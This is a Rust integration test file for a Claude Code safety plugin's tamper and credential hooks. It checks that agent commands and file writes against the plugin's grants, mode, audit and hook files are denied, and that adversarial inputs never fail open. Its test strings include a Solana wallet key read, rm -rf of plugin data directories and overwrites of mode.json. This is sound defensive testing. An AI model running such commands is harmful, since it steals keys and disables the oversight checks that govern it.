            json!({ "file_path": format!("{home}/.safe-ai-skill/mode.json"), "old_string": "a", "new_string": "b" }),
        ),
        (
            "MultiEdit",
            json!({ "file_path": format!("{}/.safe-ai-skill/spend.json", sb.project()), "edits": [] }),
        ),
        (
            "NotebookEdit",
            json!({ "notebook_path": format!("{}/x.ipynb", sb.data()), "new_source": "" }),
        ),
        (
            "Write",
            json!({ "file_path": format!("{}/hooks/hooks.json", sb.root()), "content": "{}" }),
        ),
        (
            "Write",
            json!({ "file_path": format!("{home}/.claude/plugins/cache/stbr/safe-ai-skill/1.0.1/policy/default.policy.yaml"), "content": "" }),
        ),
        (
            "Write",
            json!({ "file_path": format!("{}/.safe-ai-skill/audit.jsonl", sb.project()), "content": "" }),
        ),
        (
            "Write",
            json!({ "file_path": format!("{home}/.Claude/Plugins/Data/Safe-AI-Skill-stbr/Grants.json"), "content": "" }),
        ),
        (
            "Write",
            json!({ "file_path": "C:\\Users\\u\\.claude\\plugins\\data\\safe-ai-skill-stbr\\grants.json", "content": "" }),
        ),
        (
            "Write",
            json!({ "file_path": format!("{home}/.claude/plugins/data/x/../safe-ai-skill-stbr/mode.json"), "content": "" }),
        ),
    ];
    for (tool, input) in cases {
        let what = format!("{tool} {input}");
        assert_deny(&sb.file(tool, input), &what);
    }
}

#[test]
fn project_policy_and_ordinary_files_have_no_opinion() {
    let sb = Sandbox::new("tw-okfiles");
    for path in [
        format!("{}/.safe-ai-skill/policy.yaml", sb.project()),
        format!("{}/src/main.rs", sb.project()),
        format!("{}/README.md", sb.root()),
    ] {
        assert_no_opinion(&sb.write(&path), &path);
    }
}

#[cfg(unix)]
#[test]
fn write_through_symlink_into_data_dir_denies() {
    let sb = Sandbox::new("tw-link");
    let target = sb.home.join(".claude/plugins/data/safe-ai-skill-stbr");
    std::fs::create_dir_all(&target).unwrap();
    std::os::unix::fs::symlink(&target, sb.project.join("state")).unwrap();
    let path = format!("{}/state/grants.json", sb.project());
    assert_deny(&sb.write(&path), &path);
}

#[test]
fn every_installed_data_dir_name_is_protected() {
    // `safe-ai-skill-safe-ai-skill` after the marketplace rename, `safe-ai-skill-stbr` for
    // ai-kit users, and either under `$CLAUDE_CONFIG_DIR` instead of `~/.claude`.
    let sb = Sandbox::new("tw-names");
    let home = sb.home();
    for cmd in [
        "cat ~/.claude/plugins/data/safe-ai-skill-safe-ai-skill/grants.json".to_string(),
        "cat ~/.claude/plugins/data/safe-ai-skill-stbr/grants.json".to_string(),
        "echo {} > $CLAUDE_CONFIG_DIR/plugins/data/safe-ai-skill-stbr/mode.json".to_string(),
        "rm \"${CLAUDE_CONFIG_DIR}\"/plugins/data/safe-ai-skill-safe-ai-skill/spend.json"
            .to_string(),
        "rm -rf ~/.claude/plugins/data/safe-ai-skill-*".to_string(),
        format!("cp x {home}/cfg/plugins/data/safe-ai-skill-safe-ai-skill/lockfile.json"),
        "sed -i s/a/b/ ~/.claude/plugins/cache/safe-ai-skill/safe-ai-skill/1.1.0/hooks/hooks.json"
            .to_string(),
    ] {
        assert_deny(&sb.bash(&cmd), &cmd);
    }
    for path in [
        format!("{home}/.claude/plugins/data/safe-ai-skill-safe-ai-skill/grants.json"),
        format!("{home}/cfg/plugins/data/safe-ai-skill-stbr/mode.json"),
        format!("{home}/.claude/plugins/cache/safe-ai-skill/safe-ai-skill/1.1.0/hooks/hooks.json"),
    ] {
        assert_deny(&sb.write(&path), &path);
    }
}

#[test]
fn unreadable_payload_asks() {
    let sb = Sandbox::new("tw-unread");
    let deep = format!(
        r#"{{"tool_name":"Write","tool_input":{{"file_path":{}"x"{}}}}}"#,
        "[".repeat(200),
        "]".repeat(200)
    );
    let oversized = json!({
        "tool_name": "Write",
        "cwd": sb.project(),
        "tool_input": {
            "file_path": format!("{}/big.json", sb.project()),
            "content": "x".repeat(1 << 20),
        },
    })
    .to_string();
    for (what, body) in [
        (
            "malformed",
            r#"{"tool_name":"Write","tool_input":{"file_path":"#.to_string(),
        ),
        (
            "lone surrogate",
            r#"{"tool_name":"Write","tool_input":{"file_path":"/p/\ud800x"}}"#.to_string(),
        ),
        (
            "wrong field type",
            json!({ "tool_name": "Write", "cwd": 5, "tool_input": { "file_path": "/p/x" } })
                .to_string(),
        ),
        ("nested too deep", deep),
        ("oversized", oversized),
    ] {
        let run = sb.raw("gate-tamper", body);
        assert_eq!(
            verdict(&run).as_deref(),
            Some("ask"),
            "{what}: {}",
            run.stdout
        );
    }
    let audit = std::fs::read_to_string(sb.data.join("audit.jsonl")).expect("audit.jsonl");
    assert!(
        audit.contains("\"unreadable\""),
        "unreadable asks are audited as unreadable: {audit}"
    );
}

#[test]
fn empty_payload_has_no_opinion() {
    let sb = Sandbox::new("tw-empty");
    assert_no_opinion(&sb.raw("gate-tamper", String::new()), "empty stdin");
    assert_no_opinion(&sb.raw("gate-tamper", " \n".to_string()), "blank stdin");
}

#[test]
fn tamper_deny_is_audited() {
    let sb = Sandbox::new("tw-audit");
    let run = sb.write(&format!("{}/.safe-ai-skill/grants.json", sb.home()));
    assert_deny(&run, "audit probe");
    let audit = std::fs::read_to_string(sb.data.join("audit.jsonl")).expect("audit.jsonl");
    assert!(
        audit.contains("\"tamper\"") && audit.contains("deny"),
        "tamper deny not audited: {audit}"
    );
}

// ---------------------------------------------------------------------------------------
// Hook wiring
// ---------------------------------------------------------------------------------------

#[test]
fn hooks_json_wires_tamper_gate_for_file_tools() {
    let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../plugins/safe-ai-skill/hooks/hooks.json");
    let hooks: Value =
        serde_json::from_str(&std::fs::read_to_string(&path).expect("read hooks.json"))
            .expect("hooks.json is JSON");
    let entry = hooks["hooks"]["PreToolUse"]
        .as_array()
        .expect("PreToolUse array")
        .iter()
        .find(|e| e["matcher"] == "Write|Edit|MultiEdit|NotebookEdit")
        .expect("Write|Edit|MultiEdit|NotebookEdit matcher");
    let hook = &entry["hooks"][0];
    assert!(
        hook["command"]
            .as_str()
            .unwrap_or("")
            .ends_with("/bin/safe-ai-skill gate-tamper"),
        "{hook}"
    );
    assert_eq!(hook["timeout"], 10, "{hook}");
    assert_eq!(hook["onFailure"], "continue", "{hook}");
    assert!(
        hook.get("if").is_none(),
        "tripwire must be unconditional: {hook}"
    );
}

// ---------------------------------------------------------------------------------------
// Adversarial inputs: the hook must answer, quickly, and never fail open
// ---------------------------------------------------------------------------------------

/// The Bash hook's verdict on `command` and how long the process took.
fn timed_bash(sb: &Sandbox, command: &str) -> (Run, std::time::Duration) {
    let start = std::time::Instant::now();
    let run = sb.bash(command);
    (run, start.elapsed())
}

/// Well under the 10 s hook timeout: the work budget's 2 s deadline is what keeps the hook inside
/// it. Answer times count only under `SAFE_AI_SKILL_PERF`, as the other wall-clock budgets do.
const HOOK_DEADLINE: std::time::Duration = std::time::Duration::from_secs(8);

/// Claude Code's timeout for the Bash hooks (`timeout` in hooks.json): a hook still running
/// past it is skipped, which fails open.
const HOOK_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(10);

/// The binary's own deadline for a PreToolUse gate (`GATE_DEADLINE` in main.rs): past it the
/// gate stops and answers `ask`.
const GATE_DEADLINE: std::time::Duration = std::time::Duration::from_secs(8);

/// How long an input built to exhaust the gate may take to be answered. The gate stops at
/// [`GATE_DEADLINE`] at the latest, so this is that plus the process's own overhead (spawn,
/// a 1 MiB stdin, exit). A release build must still answer inside [`HOOK_TIMEOUT`]; a debug
/// build is several times slower outside the deadline-bounded part, more so on a Windows
/// runner, and is not what ships, so it gets more slack.
fn exhaustion_limit() -> std::time::Duration {
    let slack_ms = match (cfg!(debug_assertions), cfg!(windows)) {
        (false, _) => 1_500,
        (true, false) => 6_000,
        (true, true) => 12_000,
    };
    GATE_DEADLINE + std::time::Duration::from_millis(slack_ms)
}

/// `command` must be answered with one of `allowed` (`None` = no opinion), exit 0, in time.
fn assert_answers(sb: &Sandbox, what: &str, command: &str, allowed: &[Option<&str>]) {
    assert_answers_within(sb, what, command, allowed, HOOK_DEADLINE);
}

/// [`assert_answers`] with `limit` in place of [`HOOK_DEADLINE`]. Every `allowed` here holds the
/// `ask` the engine's own time limits answer with, so how busy the machine is changes no verdict;
/// `limit` counts under `SAFE_AI_SKILL_PERF` only.
fn assert_answers_within(
    sb: &Sandbox,
    what: &str,
    command: &str,
    allowed: &[Option<&str>],
    limit: std::time::Duration,
) {
    let (run, took) = timed_bash(sb, command);
    assert_eq!(run.code, Some(0), "{what}: crashed\nstderr: {}", run.stderr);
    let got = verdict(&run);
    assert!(
        allowed.contains(&got.as_deref()),
        "{what}: got {got:?}, want one of {allowed:?}\nstderr: {}",
        run.stderr
    );
    if common::perf_assertions_enabled() {
        assert!(took < limit, "{what}: took {took:?}, limit {limit:?}");
    }
}

const SECRET_READ: &str = "; cat ~/.config/solana/id.json";

#[test]
fn huge_brace_sequences_never_fail_open() {
    // 40k+ brace groups in one word used to recurse once per group and abort on a stack
    // overflow: empty stdout, so both the tripwire and the secret-read guard were skipped.
    let sb = Sandbox::new("tw-braces");
    for (what, word) in [
        ("{a,b} x40k", "{a,b}".repeat(40_000)),
        ("{a..b} x60k", "{a..b}".repeat(60_000)),
        ("{,} x60k", "{,}".repeat(60_000)),
    ] {
        let deny_or_ask = [Some("deny"), Some("ask")];
        assert_answers(
            &sb,
            what,
            &format!("echo {word}{SECRET_READ}"),
            &deny_or_ask,
        );
        assert_answers(
            &sb,
            what,
            &format!("echo {word} > ~/.claude/plugins/data/safe-ai-skill-stbr/mode.json"),
            &deny_or_ask,
        );
        assert_answers(&sb, what, &format!("echo {word}"), &[None, Some("ask")]);
    }
}

#[test]
fn unclosed_braces_are_linear() {
    // Each unclosed `{` used to rescan the rest of the word: 120 KB took 13.5 s. The unit tests
    // of `gates::tamper` bound that work in CPU time; here the answer time counts under
    // `SAFE_AI_SKILL_PERF` only.
    let sb = Sandbox::new("tw-unclosed");
    let word = "{a,".repeat(40_000);
    assert_answers(
        &sb,
        "unclosed {a,",
        &format!("echo {word}{SECRET_READ}"),
        &[Some("deny"), Some("ask")],
    );
    let nested = format!("{}b{}", "{a,".repeat(40_000), "}".repeat(40_000));
    assert_answers(
        &sb,
        "nested {a,{a,…}}",
        &format!("echo {nested}{SECRET_READ}"),
        &[Some("deny"), Some("ask")],
    );
}

/// The credential gate's 512-command cap wins an ask tie with the tripwire.
/// Only a default build can also answer from the gate deadline under load.
fn is_exhaustion_reason(reason: &str) -> bool {
    const WORK_BUDGET: &str = "safe-ai-skill: command too complex to inspect; review manually.";
    const COMMAND_CAP: &str =
        "Command too complex to inspect for credential paths (more than 512 commands); review it manually.";
    const GATE_TIMEOUT: &str =
        "safe-ai-skill: the gate did not finish within its time limit; review this call manually.";
    matches!(reason, WORK_BUDGET | COMMAND_CAP) || (!common::TEST_HOOKS && reason == GATE_TIMEOUT)
}

#[test]
fn work_budget_exhaustion_asks() {
    // A chain of relative `cd`s just under the 1 MiB stdin cap (so the payload is read, not
    // refused as oversized) is more than the tripwire will inspect: it must ask (a hard
    // guard), never answer with no opinion. Under `SAFE_AI_SKILL_PERF`, `exhaustion_limit` allows
    // for the process overhead on top of the gate's own 8 s deadline.
    let sb = Sandbox::new("tw-budget");
    // A debug build reads text several times slower, and the gate's deadline is the same.
    let size = if cfg!(debug_assertions) {
        1 << 18
    } else {
        1 << 20
    };
    let chain = "cd x && ".repeat((size - 4096) / 8);
    let limit = exhaustion_limit();
    assert!(cfg!(debug_assertions) || limit < HOOK_TIMEOUT, "{limit:?}");
    // A test-hooks build gives the engine's time limits ten minutes, so only the work units stop
    // the scan (at the lowest priority on a loaded machine this payload took past a minute).
    let extra: &[(&str, &str)] = if common::TEST_HOOKS {
        &[("SAFE_AI_SKILL_TEST_BUDGET_MS", "600000")]
    } else {
        &[]
    };
    let payload = json!({
        "session_id": "it-tamper",
        "cwd": sb.project(),
        "hook_event_name": "PreToolUse",
        "tool_name": "Bash",
        "tool_input": { "command": &chain },
    });
    let body = payload.to_string();
    let start = std::time::Instant::now();
    let run = sb.invoke_with("gate-bash-secrets", body, &sb.project(), extra);
    let took = start.elapsed();
    assert_eq!(run.code, Some(0), "{}", run.stderr);
    assert_eq!(verdict(&run).as_deref(), Some("ask"), "{}", run.stderr);
    let why = reason(&run);
    assert!(is_exhaustion_reason(&why), "{why} (in {took:?})");
    if common::perf_assertions_enabled() {
        assert!(took < limit, "took {took:?}, limit {limit:?}");
    }
    // With a secret read after the chain the answer may come from the gate deadline instead
    // of the budget; either way it must be deny or ask, in bounded time.
    assert_answers_within(
        &sb,
        "cd chain + secret read",
        &format!("{chain}true{SECRET_READ}"),
        &[Some("deny"), Some("ask")],
        limit,
    );
}

/// The work budget's wall-clock backstop (`WORK_TIME` in gates/tamper.rs).
const WORK_TIME: std::time::Duration = std::time::Duration::from_secs(2);

/// `command` must be answered with one of `allowed`, exit 0, however busy the machine is. A
/// `test-hooks` build gives the engine's wall-clock limits (the work budget's time, the gate
/// deadline) a minute (`SAFE_AI_SKILL_TEST_BUDGET_MS`), so only the work units, or a run of a
/// minute, reach them. A default build keeps its limits: there a run that took past
/// [`WORK_TIME`] may also give the work budget's or the gate deadline's ask. The answer time
/// counts only under `SAFE_AI_SKILL_PERF`.
fn assert_answers_on_units(sb: &Sandbox, what: &str, command: &str, allowed: &[Option<&str>]) {
    let payload = json!({
        "session_id": "it-tamper",
        "cwd": sb.project(),
        "hook_event_name": "PreToolUse",
        "tool_name": "Bash",
        "tool_input": { "command": command },
    });
    let extra: &[(&str, &str)] = if common::TEST_HOOKS {
        &[("SAFE_AI_SKILL_TEST_BUDGET_MS", "60000")]
    } else {
        &[]
    };
    let start = std::time::Instant::now();
    let run = sb.invoke_with(
        "gate-bash-secrets",
        payload.to_string(),
        &sb.project(),
        extra,
    );
    let took = start.elapsed();
    assert_eq!(run.code, Some(0), "{what}: crashed\nstderr: {}", run.stderr);
    let got = verdict(&run);
    let out_of_time = !common::TEST_HOOKS
        && took >= WORK_TIME
        && got.as_deref() == Some("ask")
        && is_exhaustion_reason(&reason(&run));
    assert!(
        allowed.contains(&got.as_deref()) || out_of_time,
        "{what}: got {got:?} in {took:?}, want one of {allowed:?}\nstdout: {}\nstderr: {}",
        run.stdout,
        run.stderr
    );
    if common::perf_assertions_enabled() {
        assert!(
            took < HOOK_DEADLINE,
            "{what}: took {took:?}, limit {HOOK_DEADLINE:?}"
        );
    }
}

#[test]
fn long_cd_chain_keeps_the_secret_read_deny() {
    // A few hundred relative `cd`s once made the cd-following gates grow without bound, so a
    // 3 KB command hit the gate deadline and a secret read came back as ask instead of deny.
    let sb = Sandbox::new("tw-cdchain");
    let chain = "cd x && ".repeat(400);
    assert_answers_on_units(
        &sb,
        "400 cds + secret read",
        &format!("{chain}true{SECRET_READ}"),
        &[Some("deny")],
    );
    for tail in ["echo hi > out.txt", "rm -f junk"] {
        assert_answers_on_units(&sb, tail, &format!("{chain}{tail}"), &[None, Some("ask")]);
    }
}

#[test]
fn megabyte_of_ordinary_words_answers_in_time() {
    let sb = Sandbox::new("tw-mib");
    let mib = 1 << 20;
    for (what, command) in [
        ("{a,b} words", format!("echo {}", "{a,b} ".repeat(mib / 6))),
        ("glob words", format!("ls {}", "src/*.rs ".repeat(mib / 9))),
        ("glob chars", format!("echo {}", "*?[".repeat(mib / 3))),
        ("$HOME words", format!("echo {}*", "$HOME".repeat(mib / 5))),
        ("-C flags", format!("env {}", "-C ".repeat(mib / 3))),
        ("${IFS runs", format!("echo {}", "${IFS".repeat(mib / 5))),
    ] {
        assert_answers(&sb, what, &command, &[None, Some("ask")]);
    }
}

// ---------------------------------------------------------------------------------------
// The `plugins/data` rule is anchored to Claude Code's config dir
// ---------------------------------------------------------------------------------------

#[test]
fn project_plugins_data_dir_has_no_opinion() {
    let sb = Sandbox::new("tw-projdata");
    std::fs::create_dir_all(sb.project.join("src/plugins/data")).unwrap();
    for cmd in [
        "cd src/plugins/data && rm -f *.tmp",
        "rm -rf src/plugins/data/*",
        "rm -rf ./src/plugins/data/safe-ai-skill-x",
    ] {
        assert_no_opinion(&sb.bash(cmd), cmd);
    }
    let home = sb.home();
    for cmd in [
        "cd ~/.claude/plugins/data && rm -f *.tmp".to_string(),
        "rm -rf ~/.claude/plugins/data/*".to_string(),
        format!("cd {home}/.claude && rm -rf plugins/data/*"),
    ] {
        assert_deny(&sb.bash(&cmd), &cmd);
    }
}

#[test]
fn custom_config_dir_plugins_data_is_protected() {
    let sb = Sandbox::new("tw-cfgdir");
    let home = sb.home();
    let cfg = format!("{home}/cfg");
    for cmd in [
        format!("rm -rf {cfg}/plugins/data/*"),
        format!("cd {cfg}/plugins/data && rm -rf sa*"),
        format!("cp x {cfg}/plugins/data/safe-ai-skill-safe-ai-skill/lockfile.json"),
    ] {
        assert_deny(&sb.bash(&cmd), &cmd);
    }
    for cmd in [
        format!("rm -rf {home}/other/plugins/data/*"),
        format!("cd {home}/other/plugins/data && rm -rf *.tmp"),
    ] {
        assert_no_opinion(&sb.bash(&cmd), &cmd);
    }
}

/// An agent's write that turns the Solana switch on asks from Medium; with the switch already on, or
/// at Off and Relaxed, it has no opinion.
#[cfg(feature = "test-hooks")]
#[test]
fn turning_the_solana_switch_on_asks_from_medium() {
    use safe_ai_skill::policy::tier::Tier;
    let sb = Sandbox::new("tw-switch-on");
    std::fs::create_dir_all(sb.project.join(".claude")).unwrap();
    std::fs::create_dir_all(sb.project.join(".safe-ai-skill")).unwrap();
    let policy = format!("{}/.safe-ai-skill/policy.yaml", sb.project());
    let kit = format!("{}/.claude/security.json", sb.project());
    let run = |sub: &str, tool: &str, input: Value, tier: Tier, on: bool| {
        let payload = json!({
            "session_id": "it-switch",
            "cwd": sb.project(),
            "hook_event_name": "PreToolUse",
            "tool_name": tool,
            "tool_input": input,
        });
        let call = Invocation::new(&[sub])
            .plugin_data(&sb.data)
            .home(sb.home.path())
            .env("CLAUDE_PLUGIN_ROOT", &sb.root())
            .env("CLAUDE_CONFIG_DIR", &format!("{}/cfg", sb.home()))
            .env("CLAUDE_PROJECT_DIR", &sb.project())
            .tier(tier)
            .solana(on)
            .stdin(payload.to_string());
        verdict(&call.run())
    };
    for tier in Tier::ALL {
        let want = (tier >= Tier::Medium).then(|| "ask".to_string());
        let write = json!({ "file_path": policy, "content": "solana: on\n" });
        assert_eq!(
            run("gate-tamper", "Write", write.clone(), tier, false),
            want,
            "{tier:?}"
        );
        assert_eq!(
            run("gate-tamper", "Write", write, tier, true),
            None,
            "{tier:?}"
        );
        let append = json!({ "command": "echo 'solana: on' >> .safe-ai-skill/policy.yaml" });
        let bash = "gate-bash-secrets";
        assert_eq!(
            run(bash, "Bash", append.clone(), tier, false),
            want,
            "{tier:?}"
        );
        assert_eq!(run(bash, "Bash", append, tier, true), None, "{tier:?}");
        // A kit's own tier file is no switch.
        let created = json!({ "file_path": kit, "content": "{}" });
        assert_eq!(
            run("gate-tamper", "Write", created, tier, false),
            None,
            "{tier:?}"
        );
        let touch = json!({ "command": "touch .claude/security.json" });
        assert_eq!(run(bash, "Bash", touch, tier, false), None, "{tier:?}");
    }
}
